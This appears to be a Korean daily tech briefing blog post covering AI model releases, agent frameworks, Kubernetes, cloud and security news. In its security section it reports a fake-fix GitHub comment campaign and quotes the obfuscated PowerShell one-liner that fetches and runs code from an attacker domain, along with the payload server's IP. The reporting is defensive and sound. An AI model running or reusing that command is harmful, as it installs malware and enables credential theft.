---
layout: post
title: "데일리 AI·Kubernetes·프리랜서 브리핑 — 2026-12-20"
date: 2026-12-20 08:15:00 +0900
categories: [AI, Kubernetes, Cloud, Freelance]
tags: [AI, Anthropic, Rattle, Prime Intellect, INTELLECT-4, Meta, Muse, OpenAI, Codex, Claude Code, Kubernetes, CISA, KEV, ConnectWise, Barracuda, Linux, Project Zero, MCP, CrewAI, Agno, Pydantic, Ollama, Arize, Texas, PUC, Wishket]
---

2026-12-19(KST) 하루와 12-20 새벽 사이에 나온 1차 출처를 정리했습니다. **토요일의 주제는 "AI가 AI를 만드는 속도를 누가 조절하나"입니다.** Anthropic은 다음 Opus 모델부터 **LLM 사전학습 연구를 막겠다**고 공지했고(12-18, 현지 12-19 확산), 같은 주 공개한 **검증 언어 Rattle**로 "AI가 쓴 코드를 증명으로 확인"하는 쪽을 내놨습니다. 모델 쪽에서는 Prime Intellect가 **INTELLECT-4**(284B MoE, 13B 활성, MIT)를 열었습니다. 보안은 **ConnectWise R1Soft·Continuity 백업 에이전트 인증 우회(CVE-2026-155756, CVSS 9.8)** 와 Google Project Zero가 공개한 **Linux TCP 결함 CVE-2026-98432의 새 트리거(RSS + IP 단편화, MPTCP 없이도)** 가 눈에 띄고, GitHub 이슈의 **가짜 수정 답글**이 Codex·Claude Code 사용자를 노립니다. 커널은 **7.3.10** 과 롱텀 5종이 12-19 나왔고, Kubernetes 블로그는 v1.38 **볼륨 파일 소유자 UID 베타**를, MCP는 **Python SDK v2.4.0** 을 냈습니다. 그린 컴퓨팅은 텍사스 PUC가 **대형부하 송전요금 규칙(85%·180회·75MW)** 을 12-17 의결한 내용이 12-19 보도로 확인됐습니다.

**라벨 범례**

- **[사실]** — 1차·공식 출처(벤더 공식 문서, 릴리스 노트, 보안 게시판)에서 텍스트로 확인한 내용
- **[벤더 주장]** — 벤더가 자체 측정·발표한 수치나 성능 주장. 중립 제3자 검증 여부를 함께 적음
- **[추론]** — 위 사실을 바탕으로 한 필자의 해석
- **[미확인]** — 검색 결과에는 보이지만 1차 출처로 확인하지 못한 내용

## 오늘의 핵심

- **Anthropic, AI 연구 가드레일 확대(12-18).** 다음 Opus 모델부터 **LLM 사전학습 데이터·토크나이저·아키텍처·옵티마이저·스케일링 연구를 모든 사용자 기본으로 차단**하고, 막히면 이전 Claude 모델로 자동 폴백합니다. Fable 5.2부터는 공개 모델이 LLM 연구 개발을 개선하지 못하도록 **훈련 자체를 바꿨고**, 내부 연구 모델은 예외입니다. 다음 대형 사전학습 실행을 **최소 6주 연기**, 새 프론티어 모델 능력 연구 전 **14일 대기**를 시험 중이며, 60~90일 대기와 정부 차단 권한을 담은 법을 지지합니다. 12-19 현지에서 "경쟁자 발목 잡기" 논쟁이 붙었습니다 [[72]](#ref-72) [[73]](#ref-73) [[10]](#ref-10).
- **Anthropic Rattle — Rust를 닮은 검증 언어(12-17 공개, 12-19 확산).** AnTT 증명 보조기로 계약·증명을 쓰고, 컴파일러가 **x86-64 Linux 실행 파일의 바이트까지 정확성을 증명**한다는 연구 프리뷰입니다. Apache-2.0, star 2만 돌파, 검증된 zlib 데모는 libdeflate보다 약 1.5배 빠르다고 주장하지만 **감사 없음·유지보수 안 함·프론트엔드와 AnTT는 미증명**이고, 공개 직후 파서 버그 이슈 5건(#53, #92~#95)이 열렸습니다 [[53]](#ref-53) [[56]](#ref-56).
- **Prime Intellect INTELLECT-4(12-18).** DeepSeek-V4-Flash-Base를 자체 포스트트레이닝한 **284B MoE(활성 13B), 1M 컨텍스트, MIT** 모델입니다. 파이썬을 영속 커널에서 쓰고 서브 에이전트에 위임하며 스스로 컨텍스트를 압축하는 **네이티브 RLM**으로, B200 456장·9.5일 RL로 세 추론 강도를 한 번에 학습했습니다 [벤더 주장] [[1]](#ref-1) [[2]](#ref-2).
- **보안 — ConnectWise 9.8·Linux TCP 새 트리거·GitHub 가짜 수정.** ConnectWise R1Soft·Continuity 백업 에이전트의 **CVE-2026-155756(CVSS 9.8, CWE-337)** 은 무인증 원격자가 신뢰된 Backup Manager로 인증해 명령을 실행하는 결함으로, TCP 1167 차단이 임시 완화책이고 6.18.8.275/6.18.8.274에서 고칩니다. Project Zero는 **CVE-2026-98432**를 MPTCP 없이 **RSS + IP 단편화**로 트리거하는 연구실 실험을 공개했습니다(10월 수정 커널로 재부팅이 답). OpenAI Codex·Claude Code GitHub 이슈에는 PowerShell 한 줄을 실행시키는 **가짜 수정 답글**이 달렸습니다. CISA KEV는 주말이라 신규 0건이고, **12-17 추가 3건(Barracuda·Drupal·PingAM)의 마감이 오늘 12-20**입니다 [[32]](#ref-32) [[36]](#ref-36) [[39]](#ref-39) [[41]](#ref-41).
- **커널 7.3.10·롱텀 5종(12-19), K8s 볼륨 UID 베타, MCP Python SDK v2.4.0.** Linux stable **7.3.10** 과 롱텀 **6.18.69·6.12.123·6.6.166·6.1.196** 이 나왔습니다. Kubernetes v1.38은 **`AtomicWriteVolumeUserFields`** 로 볼륨 파일 소유자 UID를 Beta(기본 활성)로 올렸고, MCP Python SDK v2.4.0은 내장 OAuth 클라이언트·Agent Skills(SEP-2640)·확장 지점(SEP-3371)을 넣으며 Python 3.10 지원을 끝냈습니다 [[66]](#ref-66) [[27]](#ref-27) [[79]](#ref-79).
- **에이전트·MLOps 릴리스.** **Agno v3.3.5**가 확률로만 답하는 **Decision Models**를 추가했고, **Pydantic AI v2.83.0**·**CrewAI 1.15.54**·**LiteLLM v1.114.2**·**Arize Phoenix 23.2.0**·**Ollama v0.40.25**(Muse Glimmer 1.5 추가)가 올라왔습니다. CSP는 주말이라 12-19~20 신규가 없고, 어제 정리에서 빠진 Apigee **DecisionCallout 정책 프리뷰**를 5번 섹션에 보강했습니다 [[16]](#ref-16) [[17]](#ref-17) [[85]](#ref-85) [[51]](#ref-51).
- **그린 컴퓨팅·프리랜서.** 텍사스 PUC가 12-17 **대형부하 송전요금 규칙**을 의결했습니다(75MW 이상, 계약 피크의 **85%**, **180회·15년**, 4CP→12CP, 2027-01-06 발효). ERCOT 대형부하 요청은 438,000MW를 넘고 거의 89%가 데이터센터입니다. 위시켓은 12-19 **신규 0건**이고, AI Agent 공고 5→9명·완주군 유지보수 138→154명으로 지원이 더 몰렸습니다 [[93]](#ref-93) [[104]](#ref-104).

---

## 1. AI & ML (Prime Intellect · Anthropic · Meta Muse · OpenAI)

**Prime Intellect — INTELLECT-4(12-18)** [사실] [[1]](#ref-1) [[2]](#ref-2)

| 항목 | 내용 |
| --- | --- |
| 구조 | MoE, **총 284B · 활성 13B**, 텍스트 전용, **1M 토큰 컨텍스트** |
| 베이스 | **DeepSeek-V4-Flash-Base**에 자체 포스트트레이닝 |
| 라이선스 | **MIT**(Hugging Face 공개) |
| 정밀도 | MXFP8, BF16 별도 제공 |
| 추론 강도 | `low` · `high` · `max` (한 번의 RL로 세 강도 학습) |
| 하네스 | **Prime Agent**(네이티브 RLM), 전용 렌더러(채팅 템플릿 없음) |

- **네이티브 RLM(recursive language model)** 입니다. 영속 커널에서 파이썬 코드를 써서 도구를 호출하고, 하위 작업을 서브 에이전트에 넘기고, 컨텍스트가 넘치면 스스로 요약·압축해 계속 작업합니다. "긴 에이전트 작업"을 대화형 모델에 프롬프트로 얹은 것이 아니라 훈련 자체를 그 구조에 맞췄다고 합니다.
- **Model Factory에서 SFT·비동기 RL·평가를 한 스택으로** 했습니다 [벤더 주장]. RL은 **B200 456장에서 9.5일·1,130스텝**, 롤아웃 500만 건 이상·동시 2만 건 이상, 롤아웃마다 Prime Sandboxes 마이크로VM(피크 6만 개 이상, 최대 48시간). 한 실행으로 세 추론 강도를 학습했고, DeepSWE max 강도 **38.0% → 56.6%**, low 강도는 시작 max 점수 위이면서 토큰 **33% 절감**. Data Factory가 SFT 시퀀스 **520만**·RL 과제 약 **2.14만** 개를 만들었습니다. `prime-rl`·`verifiers`·`Prime Agent`는 오픈소스로 함께 공개됐습니다.
- **벤치마크** [벤더 주장]: DeepSWE 1.1 **58.0**(GLM-5.3 Flash 63.7, 동일 베이스 DS-V4-Flash-0731 54.4, Inkling 2 Small 72.1), SWE-sweep **2.35**, ProgramBench 16.5, Terminal-Bench 2.1 **81.0**. 다른 모델은 각자의 운영 하네스(Claude Code·DeepSeek Harness·Pi)로 돌렸고, INTELLECT-4만 네이티브 RLM 하네스로 측정했다고 명시했습니다. AutomationBench·APEX-Agents·PI-OfficeQA v2도 평가 대상으로 적었습니다.
- [추론] 비교 공정성을 따로 봐야 합니다. INTELLECT-4만 자사 하네스로 평가하고 나머지는 제각각의 하네스로 돌렸기 때문에 수치를 곧바로 같은 선에 놓기 어렵습니다. 그래도 **"1M 컨텍스트를 넘겨서 계속 일하는" 장기 에이전트 과제를 모델 자체에 학습**시켰다는 방향은 12-17 Mistral 5(오픈웨이트 프리뷰)·12-18 Gemini Helium(병렬 서브에이전트)과 같은 주의 흐름입니다.

**Anthropic — 신규 모델 없음, 연구 통제 글은 8·9번 섹션** [사실·부재] [[6]](#ref-6)

- Anthropic 뉴스 최신 글은 12-18 "Expanding our safeguards on AI research"이고, Rattle은 GitHub 연구 프리뷰로 공개됐습니다(6·8번 섹션). 12-19 신규 모델 발표는 확인되지 않았습니다.

**Meta — Muse Interests 커넥터(12-18)** [사실] [[3]](#ref-3)

- **선택형 커넥터**로, Muse와 나눈 대화에서 만든 **관심사·쇼핑 취향 요약**을 Meta Account 프로필을 통해 Instagram·Facebook에 공유합니다. 대화 전체가 아니라 요약만 공유하고, 민감한 개인 정보는 제외한다고 합니다.
- **새 사용자는 기본 켜짐**이고 기존 사용자도 언제든 켜고 끌 수 있습니다. 설정의 커넥터에서 요약을 보거나 Muse에게 수정·삭제를 요청하거나 연결을 끊을 수 있습니다. **광고 개인화는 2027-03-31보다 빠르지 않다**고 명시했고 대부분 지역에서 순차 출시합니다.
- [추론] 광고 활용 시점을 3월 31일 이후로 미뤄 두고 "먼저 데이터를 쌓을 시간"을 벌었습니다. 대화 요약이 광고 신호가 되는 경로가 열린 만큼, Muse를 쓰는 사용자는 지금 설정에서 Interests 요약을 확인해 두는 편이 낫습니다.

**확인하면서 걸러낸 것**

- **Gemini Decision 2**는 **12-15 발표**(12-16 브리핑에서 다룸)이고, 12-19 Engadget 재보도로 다시 보였습니다 [[11]](#ref-11) [[12]](#ref-12).
- **Inworld Realtime STT-1.5**는 **12-17 발표**로 48시간 창 밖이고, 12-19 MarkTechPost 정리로 다시 보였습니다. 대화형 영어 WER 3.85%→2.53%(-34%), $0.10/오디오 시간, SAVA 턴 감지, Coval 기준 최종 전사 58ms입니다 [벤더 주장] [[13]](#ref-13) [[14]](#ref-14).
- **OpenAI** 뉴스 최신은 12-18(GPT-Live-1.2 등, 어제 정리)이고 12-19 신규 글은 확인되지 않았습니다 [[5]](#ref-5). **Google Developers 블로그**·**Meta 리서치 블로그**·**Hugging Face 블로그**도 최신 12-18입니다 [[7]](#ref-7) [[8]](#ref-8) [[9]](#ref-9).
- Qwen·DeepSeek·Kimi 등 중국계 신모델의 12-19 1차 발표는 확인하지 못했습니다 [미확인].

## 2. 에이전트 프레임워크 (Agno · Pydantic AI · CrewAI · SDK)

- **Agno v3.3.5(12-18 22:00 UTC, 12-19 07:00 KST) — 결정 모델(Decision Models) 추가** [사실] [[16]](#ref-16): 텍스트를 생성하지 않고 타입드 질문에 확률로 답하는 새 모델 유형입니다. yes/no(`Noul`·`Predicate`), `Choice`, `Score`를 `decide()`·`adecide()`로 묻습니다. 프로바이더는 **Jev(TypeSafe), PerplexityDecisions, GeminiDecisions, OpenAIDecisions**. `Agent(model=Jev(), output_schema=Ticket)`처럼 쓰면 `output_schema`의 모든 필드를 한 요청에서 채우고 `run.content`에 채운 스키마, `run.decisions`에 확률이 붙은 답이 담깁니다. 결정 모델이 못 쓰는 설정(`tools`, `instructions`, `knowledge`)은 설정 이름을 적어 오류를 냅니다. **OSManager(decision_model=...)** 는 태그 없는 Slack 스레드 답글이 실제로 답이 필요한지 먼저 결정해 감사·잡담 스레드에서 Super Agent가 돌지 않게 합니다(옵트인, 실패·시간 초과면 기존대로 실행, 태그 메시지와 DM은 항상 응답). AgentOS MCP 서버에는 **Tasks**(`enable_tasks=True`, `run_agent`가 즉시 task id 반환, `tasks/get`·`tasks/update`·`tasks/cancel`, durable queue로 재시작 후에도 유지)와 **일시정지 시 elicitation**(도구 확인·사용자 입력 대기 시 MCP 클라이언트 사용자에게 폼·링크로 물어 같은 도구 호출 안에서 계속)이 들어갔습니다. 팀에서 `pause_on_elicitation=True`도 동작합니다.
- **Pydantic AI v2.83.0(12-19 13:25 UTC)** [사실] [[17]](#ref-17): **가드레일 Span**을 공용 텔레메트리 헬퍼로 기록하고 판정한 가드레일 이름을 붙입니다. 에이전트 실행 Span에 실행 중 쓴 **capability·toolset 기록**, `ToolOutputLimits`가 도구 결과를 줄였을 때 트레이스에 표시, 워크스페이스 호출을 `workspace {operation}` Span으로 기록합니다. 그 밖에 `ManagedPrompt` 변경을 `InstructionPart(on_change='append')`로 이어 붙이기, Gemini 4에 대화 중 시스템 프롬프트를 `system_input` 스텝으로 전달, `Workspace.read_file`(`BinaryContent`), `AskUser`·`HandleDeferredToolCalls`를 Hatchet durable task에서 대기, Pax `auto` 권한이 규칙이 못 정한 호출을 실행 모델에 질의 등.
- **CrewAI 1.15.54(12-19 01:12 UTC)** [사실] [[15]](#ref-15): 기본 설치에서 `crewai`·`crewai-tools` import가 깨지던 문제만 고친 소규모 패치입니다(어제 1.15.53에 이어 하루 만).
- **Claude Agent SDK Python v0.2.200·TypeScript v0.3.353(12-18 21:18·20:34 UTC)** [사실] [[18]](#ref-18) [[19]](#ref-19): Claude Code v2.1.353과 같은 시각에 나온 버전 맞춤 릴리스로, Python 릴리스 노트는 PyPI 링크만 있습니다. **claude-code 최신은 v2.1.353 그대로**(12-19 신규 없음) [[21]](#ref-21).
- **그 밖에**: **Codex**는 12-18 알파 4개(alpha.4·5·7·8)만 있고 안정 최신은 12-17 **0.179.0** 그대로입니다 [[20]](#ref-20). **ADK Python** 최신 v1.40.0(12-18) [[22]](#ref-22), **LangGraph** 1.3.5(12-18) [[23]](#ref-23), **OpenAI Agents SDK** v0.28.0(12-18) [[24]](#ref-24) 모두 어제 정리 그대로입니다. **GitHub Changelog·Claude Changelog**도 최신 항목이 12-18이라 12-19 신규는 없습니다 [[25]](#ref-25) [[26]](#ref-26).
- [추론] 오늘의 키워드는 **"LLM 호출을 줄이는 결정 계층"** 입니다. Agno의 Decision Models은 라우팅·분류·채점을 생성 모델이 아니라 확률 모델 한 번의 호출로 처리하고, Pydantic AI는 그런 실행의 비용·가드레일·도구 결과 축약을 트레이스에 남깁니다. 12-15 Gemini Decision 2, 12-17 Databricks Decisions API와 같은 선상입니다.

## 3. Kubernetes (v1.38 볼륨 파일 소유자 UID 베타 · GKE)

- **신규 릴리스 없음** [사실·부재] [[28]](#ref-28) [[29]](#ref-29): 최신은 여전히 **v1.38.0**(12-16 16:26 UTC)이고 1.38 패치 릴리스는 없습니다. GKE 릴리스 노트 최신도 **12-16**(2026-R54)로 12-17~19 항목이 없습니다.

**K8s 공식 블로그 — "Kubernetes v1.38: A Better Way to Configure File Owner of Volume Files"(12-18)** [사실] [[27]](#ref-27) [[30]](#ref-30) [[31]](#ref-31)

- `configMap`·`secret`·`downwardAPI`·`projected` 볼륨의 **파일 사용자 소유권(UID) 필드**가 v1.38에서 **Beta**로 승격됐고, 피처 게이트 **`AtomicWriteVolumeUserFields`** 로 **기본 활성**입니다.
- **왜**: MongoDB 레플리카셋 키 파일, sshd 호스트 키처럼 파일 소유자가 정확해야 하는 소프트웨어가 있습니다. 기존에는 파일이 root 소유로 만들어져 `initContainers`를 root로 돌려 `chown`하는 우회가 필요했는데, **restricted Pod Security Standard**를 강제하는 클러스터에서는 init 컨테이너도 비root·capability 전부 제거여야 해서 불가능했습니다.
- **동작**: 볼륨 수준 **`defaultUser`** 가 그 볼륨 데이터 파일의 소유 UID를 만들 때부터 정하고, 항목 수준 **`user`** 가 개별 파일 소유 UID를 정하며 `defaultUser`보다 우선합니다. 예시에서 `configMap` 항목 `foo`는 `defaultUser: 1000`, `bar`는 `user: 1001` 소유가 되고, `projected` 볼륨에서는 `user`를 지정한 항목만 1000, 지정하지 않은 항목은 root입니다. 제안 번호는 **KEP-5936** 입니다.
- [추론] 보안 하드닝이 강한 클러스터일수록 root init 컨테이너 우회가 막혀 "파일 소유자 때문에 restricted를 못 켜는" 병목이 있었습니다. 이 Beta는 그 병목을 매니페스트 필드 하나로 없앱니다. 기본 활성이니 v1.38로 올린 뒤 기존 `initContainers chown`을 정리할 수 있는지 볼 만합니다.

## 4. 보안 (ConnectWise 9.8 · Linux TCP 새 트리거 · GitHub 가짜 수정 · KEV)

**CISA KEV — 12-19 신규 없음, 12-17 추가 3건은 오늘(12-20) 마감** [사실·부재] [[40]](#ref-40) [[41]](#ref-41) [[42]](#ref-42)

- 피드의 `catalogVersion`은 **2026.12.18**, `dateReleased` 2026-12-18 19:46 UTC, `count` **1,861** 그대로입니다. `dateAdded` **2026-12-19** 항목은 0건입니다(주말).
- **12-17 추가 3건의 마감이 오늘 2026-12-20**입니다: **Barracuda Email Security Gateway CVE-2026-151754**(웹 인터페이스 무인증 명령 인젝션, 실제 침해 관찰, 패치 BNSF-40690·9.1.x 이하는 9.4.0.033 업그레이드, CVSS 9.2) [[43]](#ref-43), **Drupal Core CVE-2026-154269**, **Ping Identity PingAM CVE-2026-133146**. 12-18 추가 10건(Mitel 8·Acronis 2)의 마감은 **12-21**(Mitel)·**2027-01-01**(Acronis)로 어제 정리한 그대로입니다.

**ConnectWise R1Soft·Continuity Backup 에이전트 인증 우회 — CVE-2026-155756(CVSS 9.8)** [사실] [[32]](#ref-32) [[33]](#ref-33) [[34]](#ref-34) [[35]](#ref-35)

| 항목 | 내용 |
| --- | --- |
| CVE·CWE | **CVE-2026-155756** · CWE-337(PRNG의 예측 가능한 시드) |
| CVSS 3.1 | **9.8** (AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H) |
| 대상 | R1Soft Server Backup Manager·Continuity Backup의 **Server Backup Agent**(Linux·Windows) |
| 조건 | 네트워크로 에이전트 서비스(TCP **1167**)에 닿을 수 있어야 함. 인터넷에 직접 노출된 환경이 위험 |
| 수정 | R1Soft: **Backup Manager 6.18.8.275 먼저**, 그다음 Linux·Windows 에이전트를 **6.18.8.275(Linux)·6.18.8.274(Windows)** 이상으로. Continuity: ConnectWise NOC이 장비를 통해 푸시(재부팅 필요 시 별도 메일) |
| 지금 조치 | TCP 1167 인바운드를 신뢰된 관리 네트워크로 제한하거나 에이전트 서비스 중지(백업 중단. 클라우드 호스팅 환경에는 이 완화책 없음) |

- **무인증 원격자가 신뢰된 Backup Manager로 인증**해 에이전트 권한으로 명령을 실행할 수 있습니다. ConnectWise는 **Critical·Priority 1(High)** 로 분류하고 "긴급 변경 또는 가능한 한 빨리" 패치하라고 권고합니다.
- 12-18 공지는 **실제 악용을 확인했다고 밝히지 않았고**, 12-20 확인 시점 **KEV에도 없습니다**. 공개 PoC도 12-19 검색 시점 확인되지 않았다는 2차 정리가 있습니다 [[35]](#ref-35).

**Linux 커널 CVE-2026-98432 — MPTCP 없이도 트리거되는 새 경로(Project Zero, 12-18)** [사실] [[36]](#ref-36) [[37]](#ref-37) [[38]](#ref-38)

- **결함**: IPv4 TCP 새 연결을 설정할 때 커널이 연결 요청의 **IP 옵션을 복사하지 않고** 새 소켓에 넘기는데, 타이밍이 어긋난 재전송이 오면 한 CPU 코어가 다른 코어가 해제한 옵션을 읽는 **use-after-free** 입니다. **커널 4.4부터** 존재했고 CVSS는 **9.8** 입니다. 10월 패치가 이미 나와 있습니다.
- **기존 공개 경로**는 **Multipath TCP** 였습니다. Anthropic은 10-27 자사 모델이 만든 익스플로잇이 MPTCP 리스너가 있는 서버에서 로그인·사용자 동작 없이 root 명령 실행을 했다고 밝혔고, Go 보안팀(10-29)과 Red Hat(12-05 갱신)은 "MPTCP를 꺼도 완전한 방어가 아니다"라고 경고해 왔습니다.
- **Jann Horn의 새 실험**: NIC의 **RSS(Receive-Side Scaling)** 는 보통 4-튜플(IP·포트)로 해시해 한 연결의 패킷을 한 코어로 보내지만, **IP 단편화 패킷은 포트가 없어 주소만으로 해시**됩니다. 로컬 SSH 서버로 연결을 열고 **중복 연결 요청을 IP 단편으로 쪼개 보내면** 두 코어가 같은 연결을 동시에 처리하게 되고, KASAN이 IPv4 옵션 코드에서 해제된 메모리 읽기를 잡았습니다. 실험은 **커널 7.2.9**(수정된 7.2.10 바로 아래), KASAN 켜짐, **200ms 지연을 패치로 넣어** 경쟁 창을 넓힌 연구실 조건이고, Horn은 "실제 공격에서 얼마나 현실적인지 탐구하려는 것이 아니다"라며 공격·코드 실행을 주장하지 않습니다. 테스트한 NIC은 Broadcom BCM5762(수신 큐 2개)입니다.
- **대응**: 10월 이후 답은 그대로 **수정 커널로 부팅**입니다. 첫 수정 안정판은 **5.10.272, 5.15.223, 6.1.190, 6.6.159, 6.12.113, 6.18.56, 7.2.10**, 메인라인은 7.3입니다. 배포판은 Ubuntu **5.15.0-203.213(22.04)·6.8.0-149.149(24.04)·7.0.0-43.43(26.04)**, Debian **6.1.190-1(12)·6.12.113-1(13)** 등이 수정판입니다. 패키지 설치만으로는 부족하고 **재부팅**이 필요합니다. 재부팅이 어렵다면 Red Hat은 **IP 헤더 옵션이 붙은 인바운드 IPv4 TCP 패킷을 nftables로 드롭**하는 완화 규칙을 안내하지만, 완전한 방어가 아니고 해당 옵션을 쓰는 트래픽을 깨뜨릴 수 있으며 OpenShift에서는 파드 간 트래픽을 덮지 않습니다. "MPTCP를 꺼서 안전하다"고 표시해 둔 호스트도 다시 점검해야 합니다 [[38]](#ref-38).

**GitHub 이슈의 "가짜 수정 답글"이 Codex·Claude Code 사용자를 노림(12-19 보도)** [사실] [[39]](#ref-39)

- 버그 리포트에 달린 답글이 그 이슈에 맞춰 **가짜 근본 원인**(원문의 오류 문자열·버전 번호 재사용)과 "이 방법으로 해결됐다"는 문구를 만들어 **PowerShell 한 줄**을 실행하라고 안내합니다. **OpenAI Codex**(issue #69311), **Anthropic Claude Code**(issue #118635), Bambu Studio, v2rayN, Audacity(유지보수자가 삭제) 등에서 확인됐습니다.
- 익명 연구자 집계로 **36개 계정·45개 저장소·악성 댓글 50건**. 일부는 몇 분 만에 달렸고, 중국어 이슈에 영어로 세부 내용을 맞춰 단 사례도 있어 **AI 생성 가능성**이 제기됐지만 미확정입니다.
- 명령은 도메인을 조각내 조립해 `syslog[.]sbs` 를 가져와 메모리에서 실행합니다(`iex (irm ("s{0}slog.s{1}" -f "y","bs"))` 같은 형태). ThreatFox에 따르면 이 도메인은 PowerShell UA에만 반응해 base64·XOR 로더를 주고, `135.126.63[.]96` 에서 ZIP을 받아 Sysinternals WinObj를 사칭한 `runtime.exe` 를 실행합니다. 최종 페이로드는 아직 미확정입니다.
- Claude Code 이슈 작성자는 가짜 답글 뒤 "실행하고 Claude를 재시작하니 task 목록이 보인다. 왜 되지?"라고 답해 **실행한 것으로 보입니다**. 해당 댓글은 abuse로 숨김 처리되고 스레드가 잠겼지만, Codex·v2rayN에서는 댓글이 남아 있다고 합니다. 실행한 기기는 감염으로 간주하고 **깨끗한 기기에서 자격증명·토큰을 회전**하라고 권고합니다.

**그날의 다른 보안 소식** [사실·보도]

- **가짜 Meta Muse iOS 앱 5개가 Facebook 계정 탈취**(12-19, The Hacker News) [[4]](#ref-4): 보안 연구자 Hussein Saleh에 따르면 App Store 심사를 "무해한 AI 도구"로 통과한 뒤 서버 설정으로 Meta 로그인 화면을 불러와 **실제 Facebook 로그인 세션을 빼갑니다**. 2단계 인증은 이미 쓰인 뒤라 막지 못하고, 비밀번호 변경만으로는 부족할 수 있습니다. 앱들은 조사 시점에 App Store에서 내려갔고, 베트남어 관리자 화면을 가진 산업화된 피싱 서비스가 백엔드라고 합니다.
- **1Password 브라우저 확장 사이드채널**(12-18, BleepingComputer) [[44]](#ref-44): 기본 설정에서 금고가 잠금 해제된 동안 방문한 어떤 사이트에도 이메일·이름·신용카드 정보가 새어 나갈 수 있다는 보고. 패치 여부는 이번 조사에서 확인하지 못했습니다 [미확인].
- **Konami 침해 최대 224만 계정**(12-19) [[45]](#ref-45): 온라인 스토어 Konami Style 계정 데이터(2003년까지 거슬러 올라감)에 접근. **Quest Diagnostics 245만 명**(12-18) [[46]](#ref-46): 10월 공개된 침해의 영향 범위가 개인·의료 정보 약 245만 명으로 확인됐습니다.

## 5. CSP (AWS · GCP · Azure)

- **12-19~20(UTC) 신규 없음** [사실·부재]: AWS What's New 최신은 **12-18 22:43 GMT**(Control Tower AFT 1.25.0) [[47]](#ref-47), Azure 최신은 **12-18 18:22 UTC**(Azure Databricks Private network gateway GA) [[48]](#ref-48), GCP 릴리스 노트 최신은 **12-18** [[49]](#ref-49) [[50]](#ref-50)입니다. 모두 어제 정리한 항목 그대로입니다.
- **어제 정리에서 빠진 12-18 GCP(Apigee) 항목** [사실] [[49]](#ref-49):
  - **DecisionCallout(AI Decision) 정책 프리뷰 [[51]](#ref-51):** 요청·응답 텍스트에 대해 최대 100개의 구조화 질문(이진 `noul`, 다지선다 `choice`, 순서척도 `score`)을 **Gemini 플랫폼 Decisions API에 한 번의 비차단 호출**로 보내고, 보정된 결과·신뢰도·확률 분포를 flow 변수에 씁니다. 라우팅·가드레일·채점에 쓰라고 내놓았습니다. Apigee 런타임 `1-18-0-apigee-12` 이상, Intermediate·Comprehensive 환경 필요, 프리뷰에서는 **텍스트만**·`locations/global` 엔드포인트만, `gemini-decision-2` 명시 지정.
  - **OpenAPI 3.1 업로드 검증 [[52]](#ref-52):** API 프록시·공유 플로우 번들 업로드 시 OpenAPI 3.1 스펙을 검증합니다. ERROR·WARNING 모두 업로드를 HTTP 400(`INVALID_ARGUMENT`)으로 거부하고, `treatResourceFileValidationErrorsAsWarnings=true`로 경고 전환이 가능합니다. 한도는 YAML 3MiB·JSON 15MiB, `northamerica-northeast1`(몬트리올) 조직은 미지원.
  - **Apigee 1-18-0-apigee-13(12-18)·hybrid v1.17.8:** 요청·응답 스트리밍이 켜진 프록시에서 XSLTransform 정책이 이제 Java 보안 샌드박스 안에서 실행되는 보안 수정 포함. **Auth Manager** 예고.
- [추론] CSP 쪽은 주말이라 비어 있지만, Apigee의 DecisionCallout은 어제 다룬 GCP "CEL 정책으로 MCP 인자 단위 결정"과 같은 방향 — **에이전트·프록시 계층에서 LLM에게 생성이 아니라 확률 판정만 맡기는** 기능이 API 게이트웨이로 내려오는 흐름입니다.

## 6. 언어 (Rattle · Node · Java/Spring · Python · Go · Rust)

**Anthropic Rattle — "AI가 쓴 코드를 증명으로 검증"하는 연구 프리뷰(12-17 공개, 12-19 확산)** [사실] [[53]](#ref-53) [[54]](#ref-54) [[55]](#ref-55)

| 항목 | 내용 |
| --- | --- |
| 무엇 | **Rust를 닮은 의존 타입(dependently-typed) 언어**. 증명 보조기 **AnTT**로 계약·증명을 쓰고, 컴파일러가 x86-64 Linux 실행 파일의 바이트까지 정확성 증명 |
| 라이선스·상태 | **Apache-2.0**, "Research preview. Not maintained and not accepting contributions." **보안 감사 없음** |
| 규모 | 12-17 15:10 UTC 저장소 생성. 12-20 확인 **star 20,687·fork 1,434**, 공개 이슈 144건(검색 기준) |
| 목표 | ① 끝까지 검증(기본 메모리 안전, 큰 시스템의 함수 정확성 증명, 환경 가정 명시) ② 빠른 컴파일(Rust 대비 debug 빌드 10배, 증분 편집→바이너리 100ms 미만 목표) ③ 빠른 바이너리(자체 호스팅 O3 백엔드, LLVM O3와 경쟁) |
| 데모 | 검증된 zlib(3개 구현, 약 500줄 스펙, AVX-512 인라인 asm 포함 증명. 예비 벤치에서 libdeflate보다 파일 전체 해제 약 **1.5배** 빠름 [연구 프리뷰·벤더]), 실수→부동소수점·SIMD·스레드까지 증명한 레이트레이서, 표현식 컴파일러, 정확 반올림 f32 함수 17개 등 |

- **증명의 경계**가 README와 감사 글에 분명히 적혀 있습니다. MIR(중간표현)과 x86·Linux 모델 위에서는 백엔드가 의미를 보존함을 증명하지만, **표면 언어→MIR 프론트엔드는 신뢰(미증명)** 이고(표면 언어에 형식 의미론이 아직 없음), 컴파일러 자체가 **아직 미검증인 AnTT와 Rust 툴체인에 의존**합니다. 증명은 x86·Linux **모델**에서 끝나며 실제 CPU·커널과의 일치는 테스트만 됐고, CPU·커널에 버그가 없고 디버거·`/proc` 기록이 없다고 가정합니다. 증명 없이 빌드한 프로그램에는 아무 보장이 없고, 신뢰할 수 없는 빌드 파일·포지 위조 캐시를 막지 못합니다.
- **공개 직후 버그 리포트**: 이슈 **#53**("Three unexpected parses", 12-18 23:38 UTC, modulovalue)과 **#92~#95**(파서 관련 4건, 12-19 06:35 UTC, jimicze)가 열려 있습니다 [[57]](#ref-57) [[58]](#ref-58). 3자 감사(Delegate)는 파일 59,147개·약 1,327만 줄을 스캔해 `sorry`·증명 구멍·사용자 정의 공리는 0건으로 봤지만, "증명은 파서가 `Grammar.antt`를 따른다는 것일 뿐 개발자 의도와 맞다는 것은 아니다"라고 짚습니다 [[56]](#ref-56). The New Stack은 증명 실패가 빌드를 막되 Bazel·`--unproved`로 끌 수 있고, `rattle`·`antt` **Agent Skills** 두 개가 구현과 증명 작성을 돕는다고 전했습니다 [[55]](#ref-55).
- [추론] Rattle은 "AI가 코드를 대량 생산하면 리뷰로는 못 따라간다"는 전제에서 나온 도구입니다. 다만 오늘의 두 Anthropic 발표(연구 가드레일과 Rattle)를 나란히 보면 **"능력은 증명으로 검증하고, 연구는 통제로 막는다"** 는 비대칭이 보입니다. 8번 특집에서 묶어 다룹니다.

